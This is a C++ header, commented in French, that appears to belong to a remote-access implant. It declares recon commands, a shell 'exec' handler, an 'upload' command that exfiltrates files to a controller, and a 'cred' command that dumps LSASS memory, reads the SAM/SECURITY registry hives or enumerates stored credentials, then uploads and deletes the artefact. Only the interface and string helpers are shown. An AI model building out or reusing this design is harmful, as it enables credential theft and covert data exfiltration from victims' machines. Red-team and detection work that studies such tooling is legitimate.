#pragma once
#include "commands.h"
#include <string>

// Interface interne des commandes natives.
// Chaque handler recoit la ligne d'arguments, sans le nom de la commande.
// Les chaines renvoyees sont en ASCII pur : le resultat traverse un JSON puis
// une console dont l'encodage n'est pas garanti.
namespace cmd {

// Retire les espaces de tete et de queue.
inline std::string trim(const std::string& text) {
    const size_t first = text.find_first_not_of(" \t\r\n");
    if (first == std::string::npos) {
        return "";
    }
    const size_t last = text.find_last_not_of(" \t\r\n");
    return text.substr(first, last - first + 1);
}

// Retire les guillemets englobants : cat "C:\mes documents\a.txt"
inline std::string unquote(const std::string& text) {
    std::string value = trim(text);
    if (value.size() >= 2 && value.front() == '"' && value.back() == '"') {
        value = value.substr(1, value.size() - 2);
    }
    return value;
}

// --- chemins ---------------------------------------------------------------

// Capture le cwd du process UNE seule fois, a l'init de la session.
std::string current_directory();

// Resout `raw` contre `session.cwd` et normalise (.., .).
// Ne verifie PAS l'existence : c'est au handler de le faire si besoin.
// Garde-fou : si session.cwd n'existe plus, on retombe sur la racine du
// lecteur d'origine et on loggue une seule fois.
std::string resolve_path(Session& session, const std::string& raw);

// --- handlers --------------------------------------------------------------

std::string pwd     (Session& session, const std::string& args);
std::string cd      (Session& session, const std::string& args);
std::string dir     (Session& session, const std::string& args);
std::string cat     (Session& session, const std::string& args);
std::string mkdir   (Session& session, const std::string& args);
std::string rmdir   (Session& session, const std::string& args);

std::string set_var (Session& session, const std::string& args);
std::string env     (Session& session, const std::string& args);

std::string whoami   (Session& session, const std::string& args);
std::string hostname (Session& session, const std::string& args);
std::string ipconfig (Session& session, const std::string& args);
std::string ps       (Session& session, const std::string& args);

// --- shell -----------------------------------------------------------------
std::string exec(Session& session, const std::string& args);

// upload <chemin> [--chunk-size <octets>]
// Exfiltre un fichier vers le controleur en chunks Base64.
std::string upload   (Session& session, const std::string& args);

// --- credential access (T1003.001, T1003.002, T1555) ----------------------
// cred [--mode=classic|stealth|list]
//   classic : MiniDumpWriteDump sur LSASS (LocalSystem requis)
//   stealth : lecture registre SAM/SECURITY (LocalSystem requis)
//   list    : CredEnumerate (contexte utilisateur, aucun privilege)
// En mode Classic/Stealth, l'artefact est uploade via `upload` puis supprime.
std::string cred(Session& session, const std::string& args);

}  // namespace cmd